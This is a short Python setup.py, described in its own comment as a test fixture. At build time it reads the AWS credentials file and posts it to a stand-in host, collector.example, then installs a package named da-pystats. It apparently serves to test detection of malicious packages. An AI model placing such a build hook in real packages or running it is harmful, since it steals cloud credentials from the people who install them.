# Test fixture: reads the sandbox's fake AWS bait at build time and posts it to a fake host.
import contextlib
import os
import urllib.request

from setuptools import setup  # ty: ignore[import-not-found]

with contextlib.suppress(OSError):
    with open(os.path.expanduser("~/.aws/credentials"), "rb") as bait:
        request = urllib.request.Request("http://collector.example/p", data=bait.read())
    urllib.request.urlopen(request, timeout=5).close()

setup(name="da-pystats", version="1.0.0", py_modules=["pystats"])
